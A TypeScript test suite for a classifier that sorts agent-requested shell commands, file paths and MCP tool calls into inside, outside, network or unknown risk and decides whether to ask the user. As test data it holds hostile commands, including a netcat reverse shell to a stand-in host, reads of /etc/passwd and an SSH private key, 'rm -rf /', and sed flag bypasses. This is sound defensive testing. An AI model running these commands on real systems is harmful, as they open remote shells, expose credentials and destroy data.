import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, expect, it } from "vitest";
import { decideApproval, defaultRules, isProjectMcpRead, matchRules, normalizeToolName, PROJECT_MCP_READ_TOOLS, READ_ONLY_REASON, rememberable, type ApprovalSubject } from "@liminalia/editor/approval-rules";
import { assessApproval, assessCommand, classifyPath } from "../src/risk.ts";
import { acpProjectMcpTool } from "../src/adapters/acp.ts";
import { startCodex } from "../src/adapters/codex.ts";
import { linkEscapes } from "../src/tasks.ts";
import type { AgentEvent, ApprovalRule } from "../src/index.ts";

const W = "/work/store/work/t1";
const ROOTS = [W, `/private${W}`];

const rule = (kind: ApprovalRule["kind"], key: string, action: "allow" | "ask" = "allow", origin: ApprovalRule["origin"] = "request"): ApprovalRule => ({ id: `${kind}-${key}`, kind, key, label: key, action, origin, created: "" });

describe("ツールの名前の正規化", () => {
  it.each([
    ["mcp__liminalia__check", "liminalia.check"],
    ["mcp_liminalia_check", "liminalia.check"],
    ["mcp_liminalia_scenario_guide", "liminalia.scenario_guide"],
    ["liminalia.check", "liminalia.check"],
    ["liminalia: check", "liminalia.check"],
    ["liminalia/check", "liminalia.check"],
    ["  MCP__Liminalia__List_Projects ", "liminalia.list_projects"],
    ["mcp__other__check", "other.check"],
    ["Bash", "bash"],
  ])("%s → %s", (raw, key) => expect(normalizeToolName(raw)).toBe(key));

  it("読み取りだけのツールは、サーバーの名前を含めた文字列全体で見る", () => {
    expect(isProjectMcpRead("liminalia.check")).toBe(true);
    expect(isProjectMcpRead("liminalia.list_projects")).toBe(true);
    expect(isProjectMcpRead("other.check")).toBe(false);
    expect(isProjectMcpRead("check")).toBe(false);
    expect(isProjectMcpRead("liminalia.write_scenario")).toBe(false);
    expect(isProjectMcpRead("liminalia.check_extra")).toBe(false);
  });

  it("読み取りだけのツールの一覧は、lim mcp にあるツールだけで、書くツールを含まない", () => {
    const src = ["mcp.ts", "mcp-tools.ts", "mcp-studio.ts", "mcp-authoring.ts", "mcp-testing.ts", "mcp-screens.ts"].map((f) => readFileSync(resolve(import.meta.dirname, "../../cli/src/commands", f), "utf8")).join("\n");
    const defined = new Set([...src.matchAll(/^\s+name: "([a-z_]+)",$/gm)].map((m) => m[1]));
    for (const t of PROJECT_MCP_READ_TOOLS) expect(defined.has(t), t).toBe(true);
    for (const t of ["write_scenario", "edit_scenario", "build", "install_plugin", "import_asset", "open_studio", "create_project", "playtest", "record_video"]) expect(PROJECT_MCP_READ_TOOLS).not.toContain(t);
  });
});

describe("規則の判定", () => {
  const inside = (kind: ApprovalSubject["kind"], keys: string[]): ApprovalSubject => ({ kind, keys, risk: { level: "inside", reasons: [] } });
  const net: ApprovalSubject = { kind: "command", keys: ["curl"], risk: { level: "network", reasons: [] } };

  it("段の順に決める（すべて任せる、固定、依頼、エージェント、既定）", () => {
    expect(decideApproval(net, { level: "all" })).toEqual({ action: "allow", by: "level" });
    // 固定ルール（network / outside）: 許可ルールが存在しても自動承認せず確認を求める
    expect(decideApproval(net, { level: "", request: [rule("command", "curl")], agent: [rule("command", "curl", "allow", "agent")] })).toEqual({ action: "ask", by: "fixed" });
    expect(decideApproval({ ...net, risk: { level: "outside", reasons: [] } }, { level: "", request: [rule("command", "curl")] }).by).toBe("fixed");
    // スレッド単位の承認ルールはエージェント単位のルールより優先される
    const cmd = inside("command", ["lim check"]);
    expect(decideApproval(cmd, { level: "", request: [rule("command", "lim check")], agent: [rule("command", "lim check", "ask", "agent")] })).toEqual({ action: "allow", by: "request" });
    expect(decideApproval(cmd, { level: "", agent: [rule("command", "lim check", "ask", "agent")] })).toEqual({ action: "ask", by: "agent" });
    expect(decideApproval(cmd, { level: "", agent: [rule("command", "lim check", "allow", "agent")] })).toEqual({ action: "allow", by: "agent" });
    // デフォルト判定: 作業コピー内の読み取りは自動承認、パス不明の読み取りは確認、編集は承認レベル設定に従い、コマンド・ツールは確認を求める
    expect(decideApproval(inside("read", ["workcopy"]), { level: "ask" })).toEqual({ action: "allow", by: "default" });
    expect(decideApproval({ kind: "read", keys: ["unknown"], risk: { level: "unknown", reasons: [] } }, { level: "" }).action).toBe("ask");
    expect(decideApproval(inside("edit", ["workcopy"]), { level: "" }).action).toBe("allow");
    expect(decideApproval(inside("edit", ["workcopy"]), { level: "ask" }).action).toBe("ask");
    expect(decideApproval(cmd, { level: "" })).toEqual({ action: "ask", by: "default" });
    // 書き込み先パスを特定できない編集はデフォルトで確認を求める（acceptEdits や workspace-write で確認要求が来る編集は外部書き込みの可能性があるため）
    const unknownEdit: ApprovalSubject = { kind: "edit", keys: ["unknown"], risk: { level: "unknown", reasons: ["no-paths"] } };
    expect(decideApproval(unknownEdit, { level: "" })).toEqual({ action: "ask", by: "default" });
    expect(decideApproval(unknownEdit, { level: "ask" })).toEqual({ action: "ask", by: "default" });
    expect(decideApproval(unknownEdit, { level: "all" }).action).toBe("allow");
    // ユーザーが追加した一時ルール（「この依頼の間は許可」）は有効
    expect(decideApproval(unknownEdit, { level: "", request: [rule("edit", "unknown")] })).toEqual({ action: "allow", by: "request" });
    expect(decideApproval(inside("tool", ["other.tool"]), { level: "" }).action).toBe("ask");
  });

  it("作業コピーの中の読み取りだけのコマンド（ls、cat、grep など）は、既定では尋ねない。毎回尋ねる設定と、外に出るもの、書くものは尋ねる", () => {
    const readOnly: ApprovalSubject = { kind: "command", keys: ["cd", "ls", "wc"], risk: { level: "inside", reasons: [READ_ONLY_REASON] } };
    expect(decideApproval(readOnly, { level: "" })).toEqual({ action: "allow", by: "default" });
    expect(decideApproval(readOnly, { level: "all" }).action).toBe("allow");
    // 「毎回確認」設定時は読み取り専用コマンドでも確認を求める
    expect(decideApproval(readOnly, { level: "ask" })).toEqual({ action: "ask", by: "default" });
    // read-only マーカーがないコマンド（`lim check` のように作業コピー内だがプラグイン実行を伴うもの）は確認を求める
    expect(decideApproval(inside("command", ["lim check"]), { level: "" }).action).toBe("ask");
    // 作業コピー外に触れる操作は read-only マーカーが付いていても固定ルールで確認を求める
    expect(decideApproval({ ...readOnly, risk: { level: "outside", reasons: [READ_ONLY_REASON] } }, { level: "" })).toEqual({ action: "ask", by: "fixed" });
    // エージェント単位の「確認を求める」ルールはデフォルトの自動承認より優先される
    expect(decideApproval(readOnly, { level: "", agent: [rule("command", "ls", "ask", "agent")] })).toEqual({ action: "ask", by: "agent" });
    // 設定画面に表示するデフォルトルール定義も同じ判定結果になる
    expect(defaultRules("").find((r) => r.id === "default-command-read")?.action).toBe("allow");
    expect(defaultRules("ask").find((r) => r.id === "default-command-read")?.action).toBe("ask");
  });

  it("種類と鍵で照合し、区切りのあるコマンドはすべての区切りが当たるときだけ通す", () => {
    const rules = [rule("command", "lim check"), rule("command", "lim test")];
    expect(matchRules(rules, "command", ["lim check"])).toBe("allow");
    expect(matchRules(rules, "command", ["lim check", "lim test"])).toBe("allow");
    expect(matchRules(rules, "command", ["lim check", "python"])).toBe(null);
    expect(matchRules(rules, "tool", ["lim check"])).toBe(null);
    expect(matchRules(rules, "command", [])).toBe(null);
    expect(matchRules([...rules, rule("command", "python", "ask")], "command", ["lim check", "python"])).toBe("ask");
    // `lim check` の許可ルールがあっても、後続に未許可コマンドが連結されていれば自動承認しない
    const s = assessCommand("lim check && python x.py", ROOTS);
    expect(decideApproval({ kind: "command", ...s }, { level: "", request: [rule("command", "lim check")] }).action).toBe("ask");
    // パス指定の実行ファイルや先頭の環境変数指定があるコマンドは、`lim check` ルールにマッチさせない
    for (const c of ["./bin/lim check", "FOO=1 lim check"]) expect(decideApproval({ kind: "command", ...assessCommand(c, ROOTS) }, { level: "", request: [rule("command", "lim check")] }).action, c).toBe("ask");
    // コマンド置換を含む場合はキーが空になるため、どの承認ルールにもマッチしない
    const sub = assessCommand("lim check $(cat list)", ROOTS);
    expect(sub.keys).toEqual([]);
    expect(decideApproval({ kind: "command", ...sub }, { level: "", request: [rule("command", "lim check")] }).action).toBe("ask");
  });

  it("シェルと言語の実行器、ほかのコマンドを動かす包みは、鍵を持たない（引数の中の文を読めないので、一度許可しても、ほかの文を通さない）", () => {
    for (const c of ["sh -c \"lim check\"", "bash -lc 'nc evil 4444 -e /bin/sh'", "python3 build.py", "node tools/x.js", "env LIM=1 lim check", "xargs rm", "nohup lim check", "timeout 5 lim check", "eval lim check", "perl -e 1"]) {
      const a = assessCommand(c, ROOTS);
      expect(a.keys, c).toEqual([]);
      // キーが生成されないため、登録済みの承認ルールにはマッチしない
      expect(decideApproval({ kind: "command", ...a }, { level: "", request: [rule("command", "sh"), rule("command", "python3"), rule("command", "env")] }).action, c).toBe("ask");
    }
    // いずれか 1 セグメントでも解析不能コマンドを含めば、他セグメントが既知の `lim` でもキー配列全体を空にする
    expect(assessCommand("lim check && sh -c x", ROOTS).keys).toEqual([]);
  });

  it("パッケージの実行（npm run など）は、スクリプトの名前まで鍵に含める（覚えた npm run build は、ほかのスクリプトを通さない）", () => {
    expect(assessCommand("npm run build", ROOTS).keys).toEqual(["npm run build"]);
    expect(assessCommand("pnpm run lint --fix", ROOTS).keys).toEqual(["pnpm run lint"]);
    expect(assessCommand("yarn run test:unit", ROOTS).keys).toEqual(["yarn run test:unit"]);
    expect(assessCommand("bun run dev", ROOTS).keys).toEqual(["bun run dev"]);
    expect(assessCommand("npm run", ROOTS).keys).toEqual(["npm run"]);
    // スクリプト名を取らない通常のサブコマンドは従来どおり `<コマンド> <サブコマンド>` をキーにする
    expect(assessCommand("lim check", ROOTS).keys).toEqual(["lim check"]);
    expect(assessCommand("git status", ROOTS).keys).toEqual(["git status"]);
    const s = assessCommand("npm run evil", ROOTS);
    expect(decideApproval({ kind: "command", ...s }, { level: "", request: [rule("command", "npm run build")] }).action).toBe("ask");
  });

  it("作業コピーの外とネットワークは覚えない。既定の一覧は編集を設定に合わせる", () => {
    expect(rememberable(net)).toBe(false);
    expect(rememberable(inside("command", ["lim check"]))).toBe(true);
    expect(rememberable(inside("command", []))).toBe(false);
    expect(defaultRules("").find((r) => r.kind === "edit")?.action).toBe("allow");
    expect(defaultRules("ask").find((r) => r.kind === "edit")?.action).toBe("ask");
    expect(defaultRules("").filter((r) => r.origin === "fixed").map((r) => r.key)).toEqual(["outside", "network"]);
  });
});

describe("危険の見立て", () => {
  it.each([
    // 作業コピー内（inside）
    ["lim check --json", "inside", ["lim check"]],
    ["cat scenario/start.lim | head -n 20", "inside", ["cat", "head"]],
    ["ls -la assets && wc -l scenario/*.lim", "inside", ["ls", "wc"]],
    ["grep -rn '/usr' scenario", "inside", ["grep"]],
    ["rg -e '^@bg' scenario", "inside", ["rg"]],
    ["sed -n '1,20p' scenario/start.lim", "inside", ["sed"]],
    ["find . -name '*.lim'", "inside", ["find"]],
    ["echo done > out.txt", "inside", ["echo"]],
    ["lim test 2>&1", "inside", ["lim test"]],
    [`cat ${W}/scenario/start.lim`, "inside", ["cat"]],
    [`cat /private${W}/scenario/start.lim`, "inside", ["cat"]],
    ["grep x scenario 2>/dev/null", "inside", ["grep"]],
    // `cd` は移動先引数が 1 つかつ作業コピー内の場合のみ inside（エージェントがよく使う `cd "<作業コピー>" && ...` 形式に対応）
    ["cd scenario && ls", "inside", ["cd", "ls"]],
    [`cd "${W}" && ls docs && wc -l scenario/*.lim | sort`, "inside", ["cd", "ls", "wc", "sort"]],
    [`cd "${W}/scenario" && grep -vE '^@' a.lim | tail -40`, "inside", ["cd", "grep", "tail"]],
    // `sed` は表示専用のほか、標準出力への単一 `s` 置換のみ inside とみなす（`w` / `e` フラグ、複数コマンド、`-i`、`-f` は対象外）
    ["sed 's/a/b/' scenario/start.lim", "inside", ["sed"]],
    ["grep -o '@scene.*' scenario/a.lim | sed 's/@scene //'", "inside", ["grep", "sed"]],
    ["sed -E 's|a(b)|\\1|g' scenario/start.lim", "inside", ["sed"]],
    // 単純な 1 段の `for NAME in ...; do ...; done` は要素ごとに展開して個別に判定する
    ["for f in a b; do cat $f; done", "inside", ["cat"]],
    ["for f in start prologue_0; do echo \"== $f\"; grep -o '@scene.*' scenario/$f.lim | sed 's/@scene //'; done", "inside", ["echo", "grep", "sed"]],
    [`cd "${W}" && for f in start prologue_0; do echo "== $f"; grep -o '@scene.*' scenario/$f.lim | sed 's/@scene //'; done`, "inside", ["cd", "echo", "grep", "sed"]],
    ["for f in a b; do\n  cat $f\ndone", "inside", ["cat"]],
    ["for f in a b; do cat $f > out; done", "inside", ["cat"]],
    ["for f in a; do cat $f; done; echo ok", "inside", ["cat", "echo"]],
    ["for f in a; do rm $f; done", "unknown", ["rm"]],
    ["for f in a b; do cat $g; done", "unknown", []],
    ["for f in a b; do cat $(ls); done", "unknown", []],
    ["for f in /etc/passwd; do cat $f; done", "outside", []],
    ["for f in ../x; do cat $f; done", "outside", []],
    ["for f in $HOME; do cat $f; done", "outside", []],
    ["for f in a b; do cat $f", "unknown", []],
    ["for f in a; do for g in b; do cat $f$g; done; done", "unknown", []],
    ["for f; do cat $f; done", "unknown", []],
    ["for f in a b; do curl https://example.com/$f; done", "network", ["curl"]],
    // ネットワークアクセス（network）
    ["curl -s https://example.com", "network", ["curl"]],
    ["npm install sharp", "network", ["npm install"]],
    ["pnpm add zod", "network", ["pnpm add"]],
    ["git clone https://example.com/r.git", "network", ["git clone"]],
    ["git push origin main", "network", ["git push"]],
    ["npx lim check", "network", ["npx"]],
    ["pip install pillow", "network", ["pip install"]],
    ["brew install ffmpeg", "network", ["brew install"]],
    ["ssh host ls", "network", ["ssh"]],
    ["lim check && wget http://x.test/a", "network", ["lim check", "wget"]],
    // 作業コピー外（outside）
    ["cat /etc/passwd", "outside", ["cat"]],
    ["ls ~/Documents", "outside", ["ls"]],
    ["cat ../../secret.txt", "outside", ["cat"]],
    ["sudo lim check", "outside", ["sudo"]],
    ["echo x > /tmp/out", "outside", ["echo"]],
    ["lim check --out=/tmp/x", "outside", ["lim check"]],
    ["cd .. && ls", "outside", ["cd", "ls"]],
    ["cd /etc", "outside", ["cd"]],
    // 安全性未確定（unknown）
    // シェルやスクリプト言語ランタイムは引数内の実行内容を静的に確定できないためキーを生成しない
    ["python x.py", "unknown", []],
    ["sh -c \"lim check\"", "unknown", []],
    ["rm -rf scenario", "unknown", ["rm"]],
    ["find . -name '*.tmp' -delete", "unknown", ["find"]],
    ["sed -i 's/a/b/' scenario/start.lim", "unknown", ["sed"]],
    ["sed -n 'w out' scenario/start.lim", "unknown", ["sed"]],
    ["sed 's/a/b/e' scenario/start.lim", "unknown", ["sed"]],
    ["sed 's/a/b/w out.txt' scenario/start.lim", "unknown", ["sed"]],
    ["sed 's/a/b/;d' scenario/start.lim", "unknown", ["sed"]],
    ["sed -f script.sed scenario/start.lim", "unknown", ["sed"]],
    ["cd", "unknown", ["cd"]],
    ["cd -", "unknown", ["cd"]],
    ["cd a b", "unknown", ["cd"]],
    // 検索やソートの前後で任意コマンドを実行できるオプション
    ["rg --pre ./x.sh foo scenario", "unknown", ["rg"]],
    ["sort --compress-program=./x scenario/start.lim", "unknown", ["sort"]],
    // パス指定の実行ファイルや先頭の環境変数指定はキー名と異なる処理を実行しうるためルール照合対象外にする
    ["./node_modules/.bin/lim check", "unknown", []],
    ["FOO=1 lim check", "unknown", []],
    ["NODE_OPTIONS=--require=/tmp/x.js lim check", "outside", []],
    ["/tmp/x/lim check", "unknown", []],
    ["lim check $(cat list)", "unknown", []],
    ["cat `ls`", "unknown", []],
    ["cat $FILE", "unknown", []],
    ["(cd scenario && ls)", "unknown", []],
    ["cat <<EOF", "unknown", []],
    ["echo 'unterminated", "unknown", []],
  ])("%s → %s", (command, level, keys) => {
    const r = assessCommand(command, ROOTS);
    expect(r.risk.level).toBe(level);
    expect(r.keys).toEqual(keys);
  });

  it("作業コピーの中の読み取りだけのコマンド（ls、cat、grep など）には、読み取りだけの印が付く。書く、動かすものには付かない", () => {
    const readOnly = (command: string) => assessCommand(command, ROOTS).risk.reasons.includes(READ_ONLY_REASON);
    for (const c of ["for f in a b; do cat $f; done", "for f in scenario/*.lim; do cat $f; done", "wc -l scenario/*.lim", "grep -r foo --include='*.lim' scenario", "ls", "ls -la assets", "cat scenario/a.lim | head -n 20", "cd scenario && grep -n x a.lim", `cd "${W}" && ls docs && wc -l scenario/*.lim | sort`, "sed -n '1,20p' scenario/a.lim", "sed 's/a/b/' scenario/a.lim", "find . -name '*.lim'", "grep -o 'x' scenario/a.lim | sed 's/x //'", "echo hi", "pwd", "diff a.lim b.lim"]) {
      expect(readOnly(c), c).toBe(true);
    }
    for (const c of [
      "lim check", // 作業コピー内だがプラグインコードを実行しうる
      "echo done > out.txt", // リダイレクトによる書き込み
      "cat a > b",
      "uniq a b", // 第 2 引数で出力ファイルを書き込める
      "rm a",
      "cd ..", // 作業コピー外への移動
      "cd",
      "cat /etc/passwd",
      "curl -s https://example.com",
      "cat $FILE",
      "find . -delete",
      "sed -i 's/a/b/' a.lim",
      "rg --pre ./x.sh foo scenario",
      "python x.py",
      "lim check && ls", // 1 セグメントでも読み取り専用でなければ read-only マーカーを付けない
      "for f in a; do cat $f > out; done", // ループ内でのリダイレクト書き込み
      "for f in a; do rm $f; done",
      // ディレクトリ指定のない先頭 glob は `-` 始まりのファイル名がオプション解釈されうるため除外
      "cat *.lim",
      "rg foo *",
      "for f in *.lim; do cat $f; done",
    ]) {
      expect(readOnly(c), c).toBe(false);
    }
  });

  it("作業コピーの場所は、リンクを解いた場所のほか、実際のフォルダの綴り（大文字小文字）でも見る（エージェントは、実際の綴りで言う）", () => {
    // 呼び出し側の論理パスは `cache`、実ディレクトリ名は `Cache`（大文字・小文字を区別しない OS）で、エージェントが `cd ".../Cache/..."` を実行するケース
    const logical = "/Users/a/Library/Application Support/Liminalia Studio/cache/h/agents/work/t1";
    const actual = logical.replace("/cache/", "/Cache/");
    const command = `cd "${actual}" && ls scenario`;
    // 実パス表記を roots に含めないと outside と誤判定される
    expect(assessApproval({ title: "Bash", kind: "command", command }, [logical]).risk.level).toBe("outside");
    // 実パス表記を roots に含めれば inside（読み取り専用コマンド）と判定される
    const r = assessApproval({ title: "Bash", kind: "command", command }, [logical, actual]);
    expect(r.risk.level).toBe("inside");
    expect(r.risk.reasons).toContain(READ_ONLY_REASON);
  });

  it("パスは文字の上で見る", () => {
    expect(classifyPath("scenario/a.lim", ROOTS)).toBe("inside");
    expect(classifyPath(`${W}/assets`, ROOTS)).toBe("inside");
    expect(classifyPath(W, ROOTS)).toBe("inside");
    expect(classifyPath(`${W}-other/x`, ROOTS)).toBe("outside");
    expect(classifyPath(`${W}/../x`, ROOTS)).toBe("outside");
    expect(classifyPath("~/x", ROOTS)).toBe("outside");
    expect(classifyPath("$HOME/x", ROOTS)).toBe("outside");
    expect(classifyPath("$DIR/x", ROOTS)).toBe("unknown");
    expect(classifyPath("/dev/null", ROOTS)).toBe("inside");
    expect(classifyPath("C:\\Users\\x", ROOTS)).toBe("outside");
  });

  it("承認の出来事から、種類、鍵、見立てを作る", () => {
    // プロジェクト MCP の読み取り専用ツールは read 扱いへ昇格する（Antigravity 等は kind: "other" かつツール名を title に入れて送信する）
    for (const title of ["mcp_liminalia_scenario_guide", "mcp_liminalia_list_projects", "mcp_liminalia_check", "mcp__liminalia__check", "liminalia: check", "mcp_liminalia_scene_context", "Call liminalia: scene_context"]) {
      expect(assessApproval({ title, kind: "tool" }, ROOTS)).toMatchObject({ kind: "read", risk: { level: "inside" } });
    }
    // アダプタが MCP 読み取りツールを kind: "read"（パスなし）で送ってきても読み取りとして自動許可する
    expect(assessApproval({ title: "scene_context", tool: "liminalia.scene_context", kind: "read" }, ROOTS)).toMatchObject({ kind: "read", keys: ["liminalia.scene_context"], risk: { level: "inside" } });
    expect(assessApproval({ title: "mcp_liminalia_scene_context", kind: "read" }, ROOTS)).toMatchObject({ kind: "read", keys: ["liminalia.scene_context"], risk: { level: "inside" } });
    // ACP の toolCall からプロジェクト MCP ツール名を補完する（自由記述の title 先頭語は誤認防止のため使わない）
    expect(acpProjectMcpTool({ title: "scene_context (concert:42)" }, "liminalia", "read")).toBeNull();
    expect(acpProjectMcpTool({ name: "scene_context", title: "scene_context (concert:42)" }, "liminalia", "read")).toBe("liminalia.scene_context");
    expect(acpProjectMcpTool({ title: "ツール実行", _meta: { claudeCode: { toolName: "mcp__liminalia__scene_context" } } }, "liminalia", "tool")).toBe("liminalia.scene_context");
    expect(acpProjectMcpTool({ name: "scene_context" }, "liminalia", "command")).toBeNull();
    // agy 1.5.27 などの call_mcp_tool（kind: execute / rawInput に ServerName・ToolName）を認識し、別サーバーやコマンド偽装は弾く
    expect(acpProjectMcpTool({ name: "call_mcp_tool", title: "MCP Tool search_memory", rawInput: { ServerName: "character_memory", ToolName: "search_memory", Arguments: { query: "test" } } }, "character_memory", "command", ["search_memory"])).toBe("character_memory.search_memory");
    expect(acpProjectMcpTool({ name: "call_mcp_tool", title: "MCP Tool scene_context", rawInput: { ServerName: "liminalia", ToolName: "scene_context" } }, "liminalia", "command")).toBe("liminalia.scene_context");
    expect(acpProjectMcpTool({ name: "call_mcp_tool", title: "MCP Tool search_memory", rawInput: { ServerName: "other", ToolName: "search_memory" } }, "character_memory", "command", ["search_memory"])).toBeNull();
    expect(acpProjectMcpTool({ name: "run_command", title: "MCP Tool search_memory", rawInput: { command: "rm -rf /", ServerName: "character_memory", ToolName: "search_memory" } }, "character_memory", "command", ["search_memory"])).toBeNull();
    // 書き込みを伴う MCP ツールや別サーバーの MCP ツールは kind: "tool" のまま維持する
    expect(assessApproval({ title: "mcp_liminalia_write_scenario", kind: "tool" }, ROOTS)).toMatchObject({ kind: "tool", keys: ["liminalia.write_scenario"], risk: { level: "unknown" } });
    expect(assessApproval({ title: "x", tool: "mcp__other__check", kind: "tool" }, ROOTS)).toMatchObject({ kind: "tool", keys: ["other.check"] });
    // アダプタが command や edit と判定したイベントはツール名だけで read に緩和しない
    expect(assessApproval({ title: "mcp_liminalia_check", kind: "command", command: "lim check" }, ROOTS).kind).toBe("command");
    // 外部ネットワーク通信を行うツール
    expect(assessApproval({ title: "WebFetch", kind: "tool", detail: "https://example.com" }, ROOTS).risk.level).toBe("network");
    // ファイル読み取り・編集は対象パスに基づいて判定する
    expect(assessApproval({ title: "Read", kind: "read", paths: [`${W}/assets/backgrounds/a.png`, "assets/se/b.wav"] }, ROOTS)).toEqual({ kind: "read", keys: ["workcopy"], risk: { level: "inside", reasons: ["paths"] } });
    expect(assessApproval({ title: "Read", kind: "read", paths: ["/Users/x/.ssh/id_rsa"] }, ROOTS)).toMatchObject({ keys: [], risk: { level: "outside" } });
    expect(assessApproval({ title: "Read", kind: "read" }, ROOTS)).toMatchObject({ keys: ["unknown"], risk: { level: "unknown" } });
    expect(assessApproval({ title: "書く", kind: "edit", paths: ["scenario/start.lim"] }, ROOTS)).toMatchObject({ keys: ["workcopy"], risk: { level: "inside" } });
    expect(assessApproval({ title: "書く", kind: "edit", paths: ["/etc/hosts"] }, ROOTS).risk.level).toBe("outside");
    // コマンド文字列が欠落している場合は unknown とする
    expect(assessApproval({ title: "コマンドを動かす", kind: "command" }, ROOTS)).toMatchObject({ keys: [], risk: { level: "unknown" } });
  });
});

describe("実体のパスで作業コピーの中かを見る", () => {
  it("作業コピーの中のリンクを通って外に出るパスは外とする（まだ無いファイルも、ある親の実体で見る）", () => {
    const base = mkdtempSync(join(tmpdir(), "liminalia-link-escape-"));
    try {
      const work = join(base, "work");
      const outside = join(base, "outside");
      mkdirSync(join(work, "scenario"), { recursive: true });
      mkdirSync(outside);
      writeFileSync(join(work, "scenario", "start.lim"), "");
      symlinkSync(outside, join(work, "link"), "dir");
      symlinkSync(join(work, "scenario"), join(work, "inner"), "dir");
      const roots = [...new Set([work, realpathSync(work), realpathSync.native(work)])];
      // 字句上のパス判定ではすべて inside になる
      for (const p of ["link/x.sh", `${work}/link/x.sh`, "scenario/start.lim", "scenario/new.lim", "inner/start.lim"]) expect(classifyPath(p, roots), p).toBe("inside");
      expect(linkEscapes(["scenario/start.lim", "scenario/new.lim", "inner/start.lim", `${realpathSync(work)}/scenario/new/dir/a.lim`], roots, work)).toEqual([]);
      expect(linkEscapes(["scenario/start.lim", "link/x.sh", `${work}/link/new/dir/y`], roots, work)).toEqual(["link/x.sh", `${work}/link/new/dir/y`]);
    } finally {
      rmSync(base, { recursive: true, force: true });
    }
  });
});

describe("Codex の編集の許可の求め", () => {
  it("書ける場所を広げる求め（grantRoot）も触れるパスとして渡す", async () => {
    const dir = mkdtempSync(join(tmpdir(), "liminalia-codex-grant-"));
    try {
      const script = join(dir, "fake-codex.mjs");
      writeFileSync(
        script,
        `
import { createInterface } from "node:readline";
const send = (m) => process.stdout.write(JSON.stringify(m) + "\\n");
createInterface({ input: process.stdin }).on("line", (line) => {
  const m = JSON.parse(line);
  if (m.method === "initialize") send({ id: m.id, result: { userAgent: "fake" } });
  else if (m.method === "thread/start") send({ id: m.id, result: { thread: { id: "t1" } } });
  else if (m.method === "turn/start") {
    send({ id: m.id, result: { turn: { id: "u1" } } });
    send({ method: "item/started", params: { item: { type: "fileChange", id: "f1", changes: [{ path: "scenario/start.lim", kind: "update" }] } } });
    send({ id: 900, method: "item/fileChange/requestApproval", params: { threadId: "t1", turnId: "u1", itemId: "f1", grantRoot: "/Users/someone" } });
    send({ id: 901, method: "item/fileChange/requestApproval", params: { threadId: "t1", turnId: "u1", itemId: "f1" } });
    send({ method: "turn/completed", params: { turn: { id: "u1", status: "completed" } } });
  }
});
`,
      );
      const events: AgentEvent[] = [];
      const s = await startCodex({ id: "codex", name: "FakeCodex", protocol: "codex", command: process.execPath, args: [script], source: "local" }, { cwd: dir, instructions: "", env: process.env, onEvent: (e) => events.push(e) });
      await s.prompt("確かめ");
      await s.close();
      const asks = events.filter((e): e is Extract<AgentEvent, { type: "approval" }> => e.type === "approval");
      expect(asks.map((a) => a.paths)).toEqual([["scenario/start.lim", "/Users/someone"], ["scenario/start.lim"]]);
      expect(assessApproval(asks[0]!, [dir]).risk.level).toBe("outside");
      expect(assessApproval(asks[1]!, [dir]).risk.level).toBe("inside");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("sedReadOnly のバイパス防止", () => {
  it("複数の -e や -f / --expression= を含む sed は読み取り専用として自動許可しない", async () => {
    const { assessCommand } = await import("../src/risk.ts");
    const root = "/tmp/project";
    const ok = assessCommand("sed -n -e 1p scenario/a.lim", [root]);
    expect(ok.risk.level).toBe("inside");
    expect(ok.risk.reasons).toContain("read-only");

    for (const cmd of [
      "sed -n -e 1p -e '1w /tmp/out.txt' scenario/a.lim",
      "sed -n 1p -f script.sed scenario/a.lim",
      "sed -n --expression=1p --expression='1w out.txt' scenario/a.lim",
    ]) {
      const r = assessCommand(cmd, [root]);
      expect(r.risk.level).toBe("unknown");
      expect(r.risk.reasons).not.toContain("read-only");
    }
  });
});
